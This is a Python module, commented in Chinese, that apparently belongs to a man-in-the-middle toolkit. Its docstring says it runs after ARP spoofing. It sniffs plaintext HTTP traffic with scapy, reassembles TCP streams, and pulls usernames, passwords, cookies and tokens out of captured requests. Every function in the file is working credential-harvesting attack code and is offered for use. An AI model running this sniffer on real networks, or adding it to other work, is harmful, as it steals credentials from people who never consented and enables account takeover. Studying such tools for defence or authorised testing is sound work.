"""HTTP 明文流量嗅探与凭据提取模块。

在 ARP 欺骗到位（或本机就是网关）后，抓取经过本机的 HTTP 流量，
从请求头/请求体里还原登录口令、Cookie、Token。

实现：用 scapy 的 sniff 抓包 + 手工重组 TCP 流，从中提取 HTTP 请求，
再用 utils.CRED_PATTERNS 提取凭据。缺 scapy 时可退化为 pcap 文件解析。

依赖：scapy（可选，用于实时抓包）。
"""

from __future__ import annotations

import threading
from typing import Callable, List, Optional

from .utils import extract_credentials, Credential

try:
    from scapy.all import sniff, IP, TCP, Raw
    HAS_SCAPY = True
except ImportError:
    HAS_SCAPY = False


class HttpSniffer:
    """抓取 HTTP 明文，回调每一条带凭据的请求。"""

    def __init__(self, iface: str, host_filter: str = "",
                 on_credential: Optional[Callable[[Credential], None]] = None,
                 verbose: bool = False):
        self.iface = iface
        self.host_filter = host_filter
        self.on_credential = on_credential
        self.verbose = verbose
        self._stop = threading.Event()
        self._thread: Optional[threading.Thread] = None
        self._credentials: List[Credential] = []
        # TCP 流重组缓冲: (src,dst,sport,dport) -> 累积字节
        self._streams: dict = {}

    # ------------------------------------------------------------------
    def _extract_http(self, data: bytes) -> Optional[dict]:
        """从字节里尝试解析一条 HTTP 请求，返回 dict 或 None。"""
        # 只处理 HTTP 请求方法
        methods = [b"GET ", b"POST ", b"PUT ", b"DELETE "]
        idx = -1
        for m in methods:
            i = data.find(m)
            if i >= 0 and (idx < 0 or i < idx):
                idx = i
        if idx < 0:
            return None
        seg = data[idx:]
        # 找 header 结束
        hend = seg.find(b"\r\n\r\n")
        if hend < 0:
            hend = seg.find(b"\n\n")
        if hend < 0:
            return None
        head = seg[:hend]
        body = seg[hend + 4:]
        head_s = head.decode("utf-8", "replace")
        lines = head_s.split("\r\n") if "\r\n" in head_s else head_s.split("\n")
        if not lines:
            return None
        request_line = lines[0]
        headers = {}
        for ln in lines[1:]:
            if ":" in ln:
                k, _, v = ln.partition(":")
                headers[k.strip().lower()] = v.strip()
        host = headers.get("host", "")
        return {
            "request_line": request_line,
            "host": host,
            "headers": headers,
            "body": body,
            "raw": seg,
        }

    def _handle_packet(self, pkt):
        if not (IP in pkt and TCP in pkt and Raw in pkt):
            return
        ip = pkt[IP]
        tcp = pkt[TCP]
        payload = bytes(pkt[Raw])
        # 只关心去往 80 端口的流量（HTTP 明文）
        if tcp.dport != 80 and tcp.sport != 80:
            return
        key = (ip.src, ip.dst, tcp.sport, tcp.dport)
        self._streams[key] = self._streams.get(key, b"") + payload
        # 限制单流缓存
        if len(self._streams[key]) > 1_000_000:
            self._streams[key] = self._streams[key][-500_000:]

        # 仅对「目标为 80」方向解析请求
        if tcp.dport == 80:
            parsed = self._extract_http(self._streams[key])
            if not parsed:
                return
            host = parsed["host"]
            if self.host_filter and self.host_filter not in host:
                return
            creds = extract_credentials(parsed["raw"])
            if not creds:
                return
            # 组装 Credential
            username = password = ""
            extra = []
            for c in creds:
                if c["category"] == "username":
                    username = c["value"]
                elif c["category"] == "password":
                    password = c["value"]
                else:
                    extra.append(f"{c['category']}={c['value'][:40]}")
            cred = Credential(
                src_ip=ip.src,
                dst_host=host or ip.dst,
                category="http",
                username=username,
                password=password,
                extra=" | ".join(extra),
            )
            self._credentials.append(cred)
            if self.verbose:
                print(cred.to_line())
            if self.on_credential:
                self.on_credential(cred)

    # ------------------------------------------------------------------
    def start(self):
        if not HAS_SCAPY:
            raise RuntimeError("实时抓包需要 scapy: pip install scapy")
        def _run():
            sniff(iface=self.iface, prn=self._handle_packet,
                  store=False, stop_filter=lambda _: self._stop.is_set())
        self._thread = threading.Thread(target=_run, daemon=True)
        self._thread.start()

    def stop(self):
        self._stop.set()

    @property
    def credentials(self) -> List[Credential]:
        return list(self._credentials)


__all__ = ["HttpSniffer", "HAS_SCAPY"]
